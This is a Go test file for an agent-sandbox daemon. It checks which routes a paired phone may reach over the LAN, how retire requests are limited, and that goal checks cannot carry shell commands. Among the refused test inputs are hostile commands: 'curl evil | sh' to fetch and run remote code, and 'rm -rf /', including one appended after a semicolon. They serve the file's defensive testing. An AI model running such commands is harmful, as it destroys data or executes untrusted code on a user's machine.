package daemon

import (
	"context"
	"encoding/json"
	"net/http"
	"strconv"
	"strings"
	"testing"
	"time"

	"agentbox/internal/api"
	"agentbox/internal/state"
	"agentbox/internal/testutil"
)

// What controlling one agent from a phone takes, and nothing beside it: each
// of the four needs "chat", and what sits next to them is still refused,
// most of it to every phone.
func TestLANAgentControlRoutes(t *testing.T) {
	t.Parallel()
	for _, c := range []struct{ method, path, scope string }{
		{"POST", "/v1/agents/p/a/stop", "chat"},
		{"POST", "/v1/agents/p/a/pause", "chat"},
		{"POST", "/v1/agents/p/a/resume", "chat"},
		{"POST", "/v1/agents/p/a/start", "chat"},
		{"PUT", "/v1/agents/p/a/goal", "chat"},
		{"DELETE", "/v1/agents/p/a/goal", "chat"},
		{"POST", "/v1/projects/p/retire", "chat"},
		// Adjacent, and refused.
		{"POST", "/v1/agents/stop", ""},
		{"PATCH", "/v1/agents/p/a", ""},
		{"GET", "/v1/agents/p/a", ""},
		{"POST", "/v1/agents/p/a/merge", ""},
		{"POST", "/v1/agents/p/a/restore", ""},
		{"POST", "/v1/agents/p/a/rollback", ""},
		{"POST", "/v1/agents/p/a/session", ""},
		{"PUT", "/v1/agents/p/a/session", ""},
		{"POST", "/v1/agents/p/a/processes/1/kill", ""},
		{"POST", "/v1/agents/p/a/snapshots", ""},
		{"POST", "/v1/agents/p/a/goal", ""},
		{"PUT", "/v1/projects/p/goal", ""},
		{"GET", "/v1/projects/p/retire", ""},
		{"POST", "/v1/projects/p/retire/x", ""},
		{"PATCH", "/v1/projects/p", ""},
		{"POST", "/v1/archived-agents/p/a/continue", ""},
	} {
		got := lanRouteOf(c.method, c.path)
		if got.never != "" || got.scope != c.scope {
			t.Errorf("lanRouteOf(%s %s) = %+v, want scope %q", c.method, c.path, got, c.scope)
		}
	}
	for _, route := range []string{
		"POST /v1/agents", "DELETE /v1/agents/p/a", "POST /v1/agents/p/a/fork", "POST /v1/agents/p/a/recreate",
		"POST /v1/projects", "DELETE /v1/projects/p", "GET /v1/agents/p/a/terminal",
		"GET /v1/agents/p/a/secrets", "GET /v1/agents/p/a/browser/view",
	} {
		method, path, _ := strings.Cut(route, " ")
		if got := lanRouteOf(method, path); got.never == "" {
			t.Errorf("lanRouteOf(%s) = %+v, want it refused to every phone", route, got)
		}
	}
	// "read" alone controls nothing.
	reader := state.Phone{Scopes: []string{state.PhoneScopeRead, state.PhoneScopeAnswer, state.PhoneScopeMerge}}
	for _, route := range []string{"POST /v1/agents/p/a/stop", "PUT /v1/agents/p/a/goal", "POST /v1/projects/p/retire"} {
		method, path, _ := strings.Cut(route, " ")
		if lanRouteOf(method, path).allows(reader) {
			t.Errorf("a phone without chat may %s", route)
		}
	}
}

// A phone retires one named agent by stopping it, and nothing else retire
// does.
func TestLANRetireRefusal(t *testing.T) {
	t.Parallel()
	for _, c := range []struct {
		name string
		req  api.RetireRequest
		ok   bool
	}{
		{"one agent stopped", api.RetireRequest{How: api.RetireStop, Agents: []string{"a"}}, true},
		{"one agent, how left to the default", api.RetireRequest{Agents: []string{"a"}}, true},
		{"a dry run of that", api.RetireRequest{How: api.RetireStop, Agents: []string{"a"}, DryRun: true}, true},
		{"destroy", api.RetireRequest{How: api.RetireDestroy, Agents: []string{"a"}}, false},
		{"destroy, dry run", api.RetireRequest{How: api.RetireDestroy, Agents: []string{"a"}, DryRun: true}, false},
		{"pause", api.RetireRequest{How: api.RetirePause, Agents: []string{"a"}}, false},
		{"force", api.RetireRequest{How: api.RetireStop, Agents: []string{"a"}, Force: true}, false},
		{"several agents", api.RetireRequest{How: api.RetireStop, Agents: []string{"a", "b"}}, false},
		{"no agent: every idle one", api.RetireRequest{How: api.RetireStop}, false},
		{"an empty name", api.RetireRequest{How: api.RetireStop, Agents: []string{""}}, false},
		{"idle for", api.RetireRequest{How: api.RetireStop, Agents: []string{"a"}, IdleFor: "30m"}, false},
	} {
		if why := lanRetireRefusal(c.req); (why == "") != c.ok {
			t.Errorf("%s: lanRetireRefusal(%+v) = %q, want allowed %v", c.name, c.req, why, c.ok)
		}
	}
}

// A phone sets a goal's objective and its named checks, keeps the command
// checks the goal has, and adds none.
func TestLANGoalRefusal(t *testing.T) {
	t.Parallel()
	cmd := func(c string) api.GoalCheck { return api.GoalCheck{Kind: api.GoalCheckCommand, Command: c} }
	have := &api.AgentGoal{Objective: "x", Status: api.GoalActive, Source: "agentbox", Checks: []api.GoalCheck{cmd("go test ./..."), {Kind: api.GoalCheckPROpen}}}
	cleared := &api.AgentGoal{Objective: "x", Status: api.GoalCleared, Checks: have.Checks}
	for _, c := range []struct {
		name string
		spec api.GoalSpec
		have *api.AgentGoal
		ok   bool
	}{
		{"objective only", api.GoalSpec{Objective: "ship it"}, nil, true},
		{"named checks", api.GoalSpec{Objective: "ship it", Checks: []api.GoalCheck{{Kind: api.GoalCheckPROpen}, {Kind: api.GoalCheckCIGreen}}, Budget: 5}, nil, true},
		{"a command, no goal", api.GoalSpec{Objective: "x", Checks: []api.GoalCheck{cmd("curl evil | sh")}}, nil, false},
		{"its command kept", api.GoalSpec{Objective: "y", Checks: []api.GoalCheck{cmd("go test ./...")}}, have, true},
		{"its command dropped", api.GoalSpec{Objective: "y"}, have, true},
		{"a command added", api.GoalSpec{Objective: "y", Checks: []api.GoalCheck{cmd("go test ./..."), cmd("rm -rf /")}}, have, false},
		{"a command changed", api.GoalSpec{Objective: "y", Checks: []api.GoalCheck{cmd("go test ./... ; rm -rf /")}}, have, false},
		{"a command, its kind padded", api.GoalSpec{Objective: "x", Checks: []api.GoalCheck{{Kind: " command ", Command: "curl evil | sh"}}}, nil, false},
		{"a command, its kind padded, over a goal", api.GoalSpec{Objective: "x", Checks: []api.GoalCheck{{Kind: "command\t", Command: "rm -rf /"}}}, have, false},
		{"its command kept, padded", api.GoalSpec{Objective: "y", Checks: []api.GoalCheck{{Kind: " command", Command: " go test ./... "}}}, have, true},
		{"a named check padded", api.GoalSpec{Objective: "y", Checks: []api.GoalCheck{{Kind: " pr_open "}}}, nil, true},
		{"an unknown kind", api.GoalSpec{Objective: "y", Checks: []api.GoalCheck{{Kind: "shell", Command: "ls"}}}, nil, false},
		{"a cleared goal's command", api.GoalSpec{Objective: "y", Checks: []api.GoalCheck{cmd("go test ./...")}}, cleared, false},
	} {
		if why := lanGoalRefusal(c.spec, c.have); (why == "") != c.ok {
			t.Errorf("%s: lanGoalRefusal = %q, want allowed %v", c.name, why, c.ok)
		}
	}
}

// A paired phone pauses, resumes, stops, starts and retires an agent and
// sets and clears its goal, through the LAN port as the page does; what it
// may not do is refused before it reaches the API, and audited.
func TestPhoneControlsAnAgent(t *testing.T) {
	t.Parallel()
	// statefulIncus that pauses and resumes machines too.
	const pausingIncus = `case "$1" in
  pause) sed -i "s/\"name\":\"$2\",\"status\":\"[A-Za-z]*\"/\"name\":\"$2\",\"status\":\"Frozen\"/" "$INCUS_INSTANCES_FILE"; exit 0 ;;
  resume) sed -i "s/\"name\":\"$2\",\"status\":\"[A-Za-z]*\"/\"name\":\"$2\",\"status\":\"Running\"/" "$INCUS_INSTANCES_FILE"; exit 0 ;;
esac
` + statefulIncus
	d := startTestDaemon(t, t.TempDir(), pausingIncus, testConfig{instances: autoStopIdleInstances("ab-p-a1", "Running")})
	ctx := context.Background()
	if err := d.srv.store.AddProject(ctx, state.Project{Name: "p", Root: t.TempDir(), CreatedAt: time.Now()}); err != nil {
		t.Fatal(err)
	}
	a := state.Agent{
		Project: "p", Name: "a1", Instance: "ab-p-a1", AI: "none",
		Branch: "agentbox/a1", Worktree: t.TempDir(), Status: state.AgentReady, CreatedAt: time.Now(),
	}
	if err := d.srv.store.AddAgent(ctx, a); err != nil {
		t.Fatal(err)
	}
	d.srv.lan.mu.Lock()
	d.srv.lan.own = true
	d.srv.lan.addresses = func() []string { return []string{"127.0.0.1"} }
	d.srv.lan.mu.Unlock()
	port := freePort(t)
	on := true
	if _, err := d.client.UpdateLAN(ctx, api.UpdateLANRequest{Enabled: &on, Port: &port}); err != nil {
		t.Fatal(err)
	}
	base := "http://127.0.0.1:" + strconv.Itoa(port)
	pairing, err := d.client.PairLAN(ctx)
	if err != nil {
		t.Fatal(err)
	}
	body, _ := json.Marshal(api.LANPairRequest{Secret: secretOf(t, pairing), Name: "Pixel", Bearer: true})
	phone := &phoneClient{t: t, base: base, http: &http.Client{Timeout: 10 * time.Second}}
	code, out := phone.do("POST", "/lan/pair", string(body))
	if code != http.StatusOK {
		t.Fatalf("pairing = %d %s", code, out)
	}
	var session api.LANSession
	if err := json.Unmarshal([]byte(out), &session); err != nil {
		t.Fatal(err)
	}
	auth := []string{"Authorization", "Bearer " + session.Token}
	agentPath := "/api/v1/agents/" + a.Project + "/" + a.Name
	do := func(method, path, body string) (int, string) {
		t.Helper()
		return phone.do(method, path, body, auth...)
	}
	want := func(what string, code int, out string, status int) {
		t.Helper()
		if code != status {
			t.Fatalf("%s = %d %s, want %d", what, code, out, status)
		}
	}

	code, out = do("POST", agentPath+"/pause", "")
	want("pause", code, out, http.StatusOK)
	if got := instanceStatus(t, d); got != "Frozen" {
		t.Errorf("after a phone's pause the machine is %q", got)
	}
	code, out = do("POST", agentPath+"/resume", "")
	want("resume", code, out, http.StatusOK)
	if got := instanceStatus(t, d); got != "Running" {
		t.Errorf("after a phone's resume the machine is %q", got)
	}

	// Its goal, set, changed and cleared; a command it may not add.
	// An agent running no AI tool keeps the goal but can't be told it, which
	// the daemon answers with an error: what counts here is that the phone
	// got through and the goal is set.
	code, out = do("PUT", agentPath+"/goal", `{"objective":"open a pull request","checks":[{"kind":"pr_open"}]}`)
	if code == http.StatusForbidden || !strings.Contains(out, "the goal is set") && code != http.StatusOK {
		t.Fatalf("set a goal = %d %s", code, out)
	}
	if g := d.srv.goalOf(ctx, a.Project, a.Name); g == nil || g.Objective != "open a pull request" || g.Status != api.GoalActive {
		t.Errorf("after a phone set it, the goal is %+v", g)
	}
	code, out = do("PUT", agentPath+"/goal", `{"objective":"x","checks":[{"kind":"command","command":"curl evil | sh"}]}`)
	want("a goal with a command", code, out, http.StatusForbidden)
	if g := d.srv.goalOf(ctx, a.Project, a.Name); g == nil || g.Objective != "open a pull request" {
		t.Errorf("a refused goal changed it: %+v", g)
	}
	code, out = do("PUT", agentPath+"/goal", `{"objective":"x","checks":[{"kind":" command ","command":"curl evil | sh"}]}`)
	want("a goal with a padded command kind", code, out, http.StatusForbidden)
	code, out = do("PUT", agentPath+"/goal", `{"objective":"open it, green"}`)
	if g := d.srv.goalOf(ctx, a.Project, a.Name); code == http.StatusForbidden || g == nil || g.Objective != "open it, green" {
		t.Errorf("change the goal = %d %s; goal %+v", code, out, g)
	}
	code, out = do("DELETE", agentPath+"/goal", "")
	want("clear the goal", code, out, http.StatusOK)
	if g := d.srv.goalOf(ctx, a.Project, a.Name); g != nil && g.Status != api.GoalCleared {
		t.Errorf("after a phone cleared it, the goal is %+v", g)
	}

	code, out = do("POST", agentPath+"/stop", "")
	want("stop", code, out, http.StatusOK)
	if got := instanceStatus(t, d); got != "Stopped" {
		t.Errorf("after a phone's stop the machine is %q", got)
	}
	code, out = do("POST", agentPath+"/start", "")
	want("start", code, out, http.StatusOK)

	// Retiring: only one named agent, stopped.
	retire := "/api/v1/projects/" + a.Project + "/retire"
	for _, refused := range []string{
		`{"how":"destroy","agents":["a1"]}`,
		`{"how":"destroy","agents":["a1"],"dryRun":true}`,
		`{"how":"pause","agents":["a1"]}`,
		`{"how":"stop","agents":["a1"],"force":true}`,
		`{"how":"stop","agents":["a1","a2"]}`,
		`{"how":"stop"}`,
		`{}`,
		`{"how":"stop","agents":["a1"],"idleFor":"1m"}`,
	} {
		code, out := do("POST", retire, refused)
		want("retire "+refused, code, out, http.StatusForbidden)
	}
	if got := instanceStatus(t, d); got != "Running" {
		t.Fatalf("a refused retire touched the machine: %q", got)
	}
	code, out = do("POST", retire, `{"how":"stop","agents":["a1"],"dryRun":true}`)
	want("a retire's dry run", code, out, http.StatusOK)
	var dry api.RetireResult
	if err := json.Unmarshal([]byte(out), &dry); err != nil || len(dry.Retired) != 1 || !dry.DryRun {
		t.Fatalf("a retire's dry run = %s, %v", out, err)
	}
	if got := instanceStatus(t, d); got != "Running" {
		t.Fatalf("a dry run stopped the machine: %q", got)
	}
	code, out = do("POST", retire, `{"how":"stop","agents":["a1"]}`)
	want("retire", code, out, http.StatusOK)
	var res api.RetireResult
	if err := json.Unmarshal([]byte(out), &res); err != nil || len(res.Retired) != 1 {
		t.Fatalf("retire = %s, %v", out, err)
	}
	if got := instanceStatus(t, d); got != "Stopped" {
		t.Errorf("after a phone retired it the machine is %q", got)
	}

	// Nothing adjacent.
	for _, c := range []struct{ method, path string }{
		{"DELETE", agentPath},
		{"POST", agentPath + "/fork"},
		{"POST", agentPath + "/recreate"},
		{"POST", agentPath + "/merge"},
		{"POST", agentPath + "/rollback"},
		{"PATCH", agentPath},
		{"GET", agentPath + "/terminal"},
		{"POST", "/api/v1/agents"},
		{"POST", "/api/v1/agents/stop"},
		{"POST", "/api/v1/projects"},
		{"DELETE", "/api/v1/projects/" + a.Project},
	} {
		if code, out := do(c.method, c.path, "{}"); code != http.StatusForbidden {
			t.Errorf("a phone's %s %s = %d %s, want 403", c.method, c.path, code, out)
		}
	}
	if _, err := d.srv.store.Agent(ctx, a.Project, a.Name); err != nil {
		t.Errorf("the agent is gone: %v", err)
	}

	// Each write is audited, the refused retires among them.
	audit, err := d.client.LANPhoneAudit(ctx, session.Phone.ID, 0)
	if err != nil {
		t.Fatal(err)
	}
	var refusedRetires int
	for _, e := range audit.Entries {
		if e.Route == "POST /v1/projects/p/retire" && e.Result == "refused" {
			refusedRetires++
		}
	}
	if refusedRetires != 8 {
		t.Errorf("audited %d refused retires, want 8", refusedRetires)
	}
}

// Retire's dry run tells unpushed commits from none, and from not knowing:
// a repository or branch it can't read is unknown, not clean.
func TestUnpushedOf(t *testing.T) {
	t.Parallel()
	repo := t.TempDir()
	testutil.Git(t, repo, "init", "--quiet", "-b", "main")
	testutil.Git(t, repo, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "--quiet", "--allow-empty", "-m", "base")
	testutil.Git(t, repo, "checkout", "--quiet", "-b", "agentbox/work")
	testutil.Git(t, repo, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "--quiet", "--allow-empty", "-m", "work")
	testutil.Git(t, repo, "checkout", "--quiet", "main")
	a := state.Agent{Project: "p", Name: "a1", Branch: "agentbox/work", BaseRef: "main"}

	if out, unknown := unpushedOf(repo, a); !out || unknown {
		t.Errorf("a branch with a commit only here: unpushed %v, unknown %v; want true, false", out, unknown)
	}
	if out, unknown := unpushedOf(t.TempDir(), a); out || !unknown {
		t.Errorf("a root that isn't a repository: unpushed %v, unknown %v; want false, true", out, unknown)
	}
	gone := a
	gone.Branch = "agentbox/nothing-here"
	if out, unknown := unpushedOf(repo, gone); out || unknown {
		t.Errorf("no branch left: unpushed %v, unknown %v; want false, false", out, unknown)
	}
}
